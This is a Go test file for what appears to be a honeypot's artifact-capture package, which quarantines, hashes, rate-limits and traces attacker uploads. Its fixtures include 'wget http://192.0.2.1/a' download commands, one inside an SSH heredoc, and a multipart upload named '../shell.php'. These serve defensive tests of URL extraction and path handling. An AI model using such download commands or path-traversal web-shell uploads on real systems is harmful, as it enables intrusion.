package artifacts

import (
	"bytes"
	"encoding/json"
	"fmt"
	"mime/multipart"
	"net/textproto"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/harperaa/gideon/v3/internal/tracer"
	"github.com/prometheus/client_golang/prometheus"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

type recordingTracer struct {
	mu     sync.Mutex
	events []tracer.Event
	block  chan struct{} // when set, TraceEvent waits for it
}

func (r *recordingTracer) TraceEvent(event tracer.Event) {
	if r.block != nil {
		<-r.block
	}
	r.mu.Lock()
	defer r.mu.Unlock()
	r.events = append(r.events, event)
}

func (r *recordingTracer) all() []tracer.Event {
	r.mu.Lock()
	defer r.mu.Unlock()
	return append([]tracer.Event(nil), r.events...)
}

// droppedCount reads gideon_artifacts_dropped_total as a scraper would.
func droppedCount(t *testing.T, reason string) float64 {
	t.Helper()
	families, err := prometheus.DefaultGatherer.Gather()
	require.NoError(t, err)
	for _, family := range families {
		if family.GetName() != "gideon_artifacts_dropped_total" {
			continue
		}
		for _, metric := range family.GetMetric() {
			if metric.GetLabel()[0].GetValue() == reason {
				return metric.GetCounter().GetValue()
			}
		}
	}
	return 0
}

func testConfig(t *testing.T) Config {
	return Config{
		Directory:              filepath.Join(t.TempDir(), "quarantine"),
		MinBodyBytes:           16,
		MaxArtifactBytes:       1 << 10,
		MaxTotalBytes:          1 << 20,
		RateLimitRequests:      100,
		RateLimitWindowSeconds: 60,
		QueueSize:              16,
	}
}

func TestCapture_StoresAndTraces(t *testing.T) {
	config := testConfig(t)
	tr := &recordingTracer{}
	c, err := New(config, tr)
	require.NoError(t, err)

	sample := testSample("#!/bin/sh\necho synthetic\n")
	sample.RemoteAddr = "192.0.2.10:4000"
	sample.SourcePort = "4000"
	require.True(t, c.Capture(sample))
	c.Close(10 * time.Second)

	events := tr.all()
	require.Len(t, events, 1)
	event := events[0]
	assert.Equal(t, "Artifact captured", event.Msg)
	assert.Equal(t, "HTTP", event.Protocol)
	assert.Equal(t, "Stateless", event.Status)
	assert.Equal(t, "session-1", event.ID)
	assert.Equal(t, "192.0.2.10", event.SourceIp)
	assert.Equal(t, "test", event.Description)
	d := computeDigest(sample.Data)
	assert.Equal(t, &tracer.Artifact{
		SHA256: d.SHA256, MD5: d.MD5, SSDeep: d.SSDeep, Size: 25,
		MimeType: "text/x-shellscript", Source: SourceHTTPUpload, Stored: true,
	}, event.Artifact)
	assert.FileExists(t, filepath.Join(config.Directory, d.SHA256))
	assert.Zero(t, c.pendingBytes.Load())
}

func TestCapture_Truncates(t *testing.T) {
	config := testConfig(t)
	tr := &recordingTracer{}
	c, err := New(config, tr)
	require.NoError(t, err)
	c.Capture(testSample(strings.Repeat("a", 5000)))
	c.Close(10 * time.Second)

	require.Len(t, tr.all(), 1)
	artifact := tr.all()[0].Artifact
	assert.True(t, artifact.Truncated)
	assert.Equal(t, config.MaxArtifactBytes, artifact.Size)
}

func TestCapture_FullQuarantineKeepsHashing(t *testing.T) {
	config := testConfig(t)
	config.MaxTotalBytes = 2 * blockSize
	tr := &recordingTracer{}
	c, err := New(config, tr)
	require.NoError(t, err)
	c.Capture(testSample("first"))
	c.Capture(testSample("second"))
	c.Close(10 * time.Second)

	events := tr.all()
	require.Len(t, events, 2)
	assert.True(t, events[0].Artifact.Stored)
	assert.False(t, events[1].Artifact.Stored)
	assert.Equal(t, computeDigest([]byte("second")).SHA256, events[1].Artifact.SHA256)
}

func TestCapture_NeverBlocksWhenTheQueueIsFull(t *testing.T) {
	config := testConfig(t)
	config.QueueSize = 2
	tr := &recordingTracer{block: make(chan struct{})}
	c, err := New(config, tr)
	require.NoError(t, err)

	before := droppedCount(t, dropQueueFull)
	accepted := 0
	done := make(chan struct{})
	go func() {
		defer close(done)
		for n := range 50 {
			if c.Capture(testSample(fmt.Sprintf("payload %d", n))) {
				accepted++
			}
		}
	}()
	select {
	case <-done:
	case <-time.After(10 * time.Second):
		t.Fatal("Capture blocked on a full queue")
	}
	// Two wait in the queue, and the worker may have taken one more.
	assert.GreaterOrEqual(t, accepted, 2)
	assert.LessOrEqual(t, accepted, 3)
	assert.InDelta(t, float64(50-accepted), droppedCount(t, dropQueueFull)-before, 0.1)

	close(tr.block)
	c.Close(10 * time.Second)
	assert.Len(t, tr.all(), accepted)
}

func TestCapture_LimitsPendingBytes(t *testing.T) {
	c, err := newCapturer(testConfig(t), &recordingTracer{})
	require.NoError(t, err)
	defer c.quarantine.close()
	c.maxPending = 10

	assert.True(t, c.Capture(testSample("12345678")))
	assert.False(t, c.Capture(testSample("12345678")))
	assert.Equal(t, int64(8), c.pendingBytes.Load())
}

func TestCapture_RateLimitIsPerSource(t *testing.T) {
	config := testConfig(t)
	config.RateLimitRequests = 2
	config.RateLimitWindowSeconds = 3600
	c, err := New(config, &recordingTracer{})
	require.NoError(t, err)
	defer c.Close(10 * time.Second)

	assert.True(t, c.Capture(testSample("1")))
	assert.True(t, c.Capture(testSample("2")))
	assert.False(t, c.Capture(testSample("3")))
	other := testSample("4")
	other.SourceIP = "198.51.100.7"
	assert.True(t, c.Capture(other))
}

func TestCapture_IgnoresSmallBodies(t *testing.T) {
	c, err := New(testConfig(t), &recordingTracer{})
	require.NoError(t, err)
	defer c.Close(10 * time.Second)

	small := testSample("user=a&pass=b")
	small.Source = SourceHTTPBody
	assert.False(t, c.Capture(small))
	assert.False(t, c.Capture(Sample{}))
}

func TestCapture_Close(t *testing.T) {
	t.Run("nil", func(t *testing.T) {
		var c *Capturer
		assert.False(t, c.Enabled())
		assert.False(t, c.Capture(testSample("x")))
		assert.Nil(t, c.Command(Origin{}, "wget http://192.0.2.1/a"))
		limit, release := c.ReadLimit(-1)
		release()
		assert.Zero(t, limit)
		c.Close(time.Second)
	})
	t.Run("rejects later samples", func(t *testing.T) {
		c, err := New(testConfig(t), &recordingTracer{})
		require.NoError(t, err)
		c.Close(10 * time.Second)
		c.Close(10 * time.Second)
		assert.False(t, c.Capture(testSample("late")))
	})
	t.Run("gives up at the deadline", func(t *testing.T) {
		tr := &recordingTracer{block: make(chan struct{})}
		c, err := New(testConfig(t), tr)
		require.NoError(t, err)
		for n := range 5 {
			c.Capture(testSample(fmt.Sprintf("payload %d", n)))
		}
		c.Close(20 * time.Millisecond)
		close(tr.block)
		select {
		case <-c.done:
		case <-time.After(10 * time.Second):
			t.Fatal("worker did not stop")
		}
		assert.LessOrEqual(t, len(tr.all()), 1, "at most the artifact in progress is finished")
	})
}

func TestCapture_Concurrent(t *testing.T) {
	config := testConfig(t)
	config.QueueSize = 1000
	config.RateLimitRequests = 1000
	tr := &recordingTracer{}
	c, err := New(config, tr)
	require.NoError(t, err)

	var wg sync.WaitGroup
	for worker := range 8 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for n := range 10 {
				c.Capture(testSample(fmt.Sprintf("payload %d", (worker+n)%5)))
				c.Command(Origin{SourceIP: "192.0.2.11"}, "wget http://192.0.2.1/a")
			}
		}()
	}
	wg.Wait()
	c.Close(30 * time.Second)
	assert.Len(t, tr.all(), 80)
	entries, err := os.ReadDir(config.Directory)
	require.NoError(t, err)
	assert.Len(t, entries, 10, "five distinct artifacts and their sidecars")
}

func TestCapturer_Command(t *testing.T) {
	config := testConfig(t)
	tr := &recordingTracer{}
	c, err := New(config, tr)
	require.NoError(t, err)
	origin := Origin{Protocol: "SSH", SessionID: "ssh-1", SourceIP: "192.0.2.12"}
	urls := c.Command(origin, "cat > x << EOF\nwget http://192.0.2.1/a\nEOF")
	c.Close(10 * time.Second)

	assert.Equal(t, []string{"http://192.0.2.1/a"}, urls)
	require.Len(t, tr.all(), 1)
	event := tr.all()[0]
	assert.Equal(t, SourceInlinePayload, event.Artifact.Source)
	assert.Equal(t, "ssh-1", event.ID)
	assert.Empty(t, event.ArtifactURLs)
	assert.Equal(t, urls, readMetadata(t, config.Directory, event.Artifact.SHA256).Observations[0].URLs)
}

func TestCapturer_ReadLimit(t *testing.T) {
	config := testConfig(t)
	c, err := newCapturer(config, &recordingTracer{})
	require.NoError(t, err)
	defer c.quarantine.close()

	limit, release := c.ReadLimit(-1)
	release()
	assert.Equal(t, config.MaxArtifactBytes, limit)

	c.config.MaxArtifactBytes = 10 << 20
	limit, release = c.ReadLimit(100)
	release()
	assert.Equal(t, int64(defaultReadLimit), limit, "a small upload needs no large buffer")

	var releases []func()
	for range largeBuffers {
		limit, release := c.ReadLimit(-1)
		assert.Equal(t, int64(10<<20), limit)
		releases = append(releases, release)
	}
	limit, _ = c.ReadLimit(-1)
	assert.Equal(t, int64(defaultReadLimit), limit)
	releases[0]()
	limit, _ = c.ReadLimit(-1)
	assert.Equal(t, int64(10<<20), limit)
}

func TestNew_RejectsInvalidConfig(t *testing.T) {
	config := testConfig(t)
	config.Directory = ""
	_, err := New(config, &recordingTracer{})
	assert.Error(t, err)

	config = testConfig(t)
	config.QueueSize = 0
	_, err = New(config, &recordingTracer{})
	assert.Error(t, err)
}

func TestSample_StringHidesContent(t *testing.T) {
	assert.NotContains(t, fmt.Sprint(testSample("secret-content")), "secret-content")
}

func multipartSample(t *testing.T, build func(*multipart.Writer)) Sample {
	t.Helper()
	var body bytes.Buffer
	writer := multipart.NewWriter(&body)
	build(writer)
	require.NoError(t, writer.Close())
	return Sample{
		Origin: Origin{SourceIP: "192.0.2.10"}, Source: SourceHTTPBody,
		Data: body.Bytes(), ContentType: writer.FormDataContentType(),
	}
}

func addFile(t *testing.T, writer *multipart.Writer, disposition, contentType, content string) {
	t.Helper()
	part, err := writer.CreatePart(textproto.MIMEHeader{
		"Content-Disposition": {disposition},
		"Content-Type":        {contentType},
	})
	require.NoError(t, err)
	_, err = part.Write([]byte(content))
	require.NoError(t, err)
}

func TestSplitMultipart(t *testing.T) {
	t.Run("files and large fields", func(t *testing.T) {
		sample := multipartSample(t, func(w *multipart.Writer) {
			require.NoError(t, w.WriteField("password", "short"))
			require.NoError(t, w.WriteField("notes", strings.Repeat("n", 20)))
			addFile(t, w, `form-data; name="f"; filename="../shell.php"`, "image/png", "<?php")
			addFile(t, w, `form-data; name="g"; filename="empty"`, "text/plain", "")
		})
		parts := splitMultipart(sample, 16)
		require.Len(t, parts, 2)
		assert.Equal(t, SourceHTTPBody, parts[0].Source)
		assert.Equal(t, SourceHTTPUpload, parts[1].Source)
		assert.Equal(t, "<?php", string(parts[1].Data))
		assert.Equal(t, "../shell.php", parts[1].Name)
		assert.Equal(t, "image/png", parts[1].ContentType)
		assert.False(t, parts[1].Truncated)
	})
	t.Run("only small fields", func(t *testing.T) {
		sample := multipartSample(t, func(w *multipart.Writer) {
			require.NoError(t, w.WriteField("password", "short"))
		})
		assert.Empty(t, splitMultipart(sample, 16))
	})
	t.Run("cut off", func(t *testing.T) {
		sample := multipartSample(t, func(w *multipart.Writer) {
			addFile(t, w, `form-data; name="f"; filename="a"`, "text/plain", strings.Repeat("x", 500))
		})
		sample.Data = sample.Data[:300]
		parts := splitMultipart(sample, 16)
		require.Len(t, parts, 1)
		assert.True(t, parts[0].Truncated)
		assert.Equal(t, SourceHTTPUpload, parts[0].Source)
	})
	t.Run("not parseable", func(t *testing.T) {
		sample := Sample{Source: SourceHTTPBody, Data: []byte(strings.Repeat("z", 50)), ContentType: "multipart/form-data; boundary=b"}
		parts := splitMultipart(sample, 16)
		require.Len(t, parts, 1)
		assert.Equal(t, sample.Data, parts[0].Data)
	})
	t.Run("too many parts", func(t *testing.T) {
		sample := multipartSample(t, func(w *multipart.Writer) {
			for n := range 40 {
				addFile(t, w, `form-data; name="f"; filename="a"`, "text/plain", fmt.Sprint(n))
			}
		})
		assert.Len(t, splitMultipart(sample, 16), maxPartsPerBody)
	})
}

func TestCapture_MultipartPartsAreRateLimited(t *testing.T) {
	config := testConfig(t)
	config.MaxArtifactBytes = 1 << 16
	config.RateLimitRequests = 3
	config.RateLimitWindowSeconds = 3600
	tr := &recordingTracer{}
	c, err := New(config, tr)
	require.NoError(t, err)
	c.Capture(multipartSample(t, func(w *multipart.Writer) {
		for n := range 10 {
			addFile(t, w, `form-data; name="f"; filename="a"`, "text/plain", fmt.Sprint(n))
		}
	}))
	c.Close(10 * time.Second)
	assert.Len(t, tr.all(), 3)
}

func TestIPLimiter_ForgetsSources(t *testing.T) {
	now := time.Unix(1000, 0)
	l := newIPLimiter(1, 1)
	l.now = func() time.Time { return now }
	l.maxIPs = 2

	assert.True(t, l.allow("192.0.2.1"))
	assert.False(t, l.allow("192.0.2.1"))
	assert.True(t, l.allow("192.0.2.2"))
	assert.True(t, l.allow("192.0.2.3"))
	assert.Len(t, l.ips, 2, "the least recently seen source made room")

	now = now.Add(limiterMinIdle)
	assert.True(t, l.allow("192.0.2.4"))
	assert.Len(t, l.ips, 1, "idle sources are removed")
}

func TestEvent_JSONContract(t *testing.T) {
	plain, err := json.Marshal(tracer.Event{Protocol: "SSH"})
	require.NoError(t, err)
	assert.NotContains(t, string(plain), "Artifact", "unchanged for other events")

	encoded, err := json.Marshal(tracer.Event{
		ArtifactURLs: []string{"http://192.0.2.1/a"},
		Artifact:     &tracer.Artifact{SHA256: "s", MD5: "m", Size: 1, MimeType: "text/plain", Source: "http_body"},
	})
	require.NoError(t, err)
	var decoded map[string]any
	require.NoError(t, json.Unmarshal(encoded, &decoded))
	assert.Equal(t, []any{"http://192.0.2.1/a"}, decoded["ArtifactURLs"])
	assert.Equal(t, map[string]any{
		"SHA256": "s", "MD5": "m", "Size": float64(1), "MimeType": "text/plain",
		"Source": "http_body", "Truncated": false, "Stored": false,
	}, decoded["Artifact"])
}
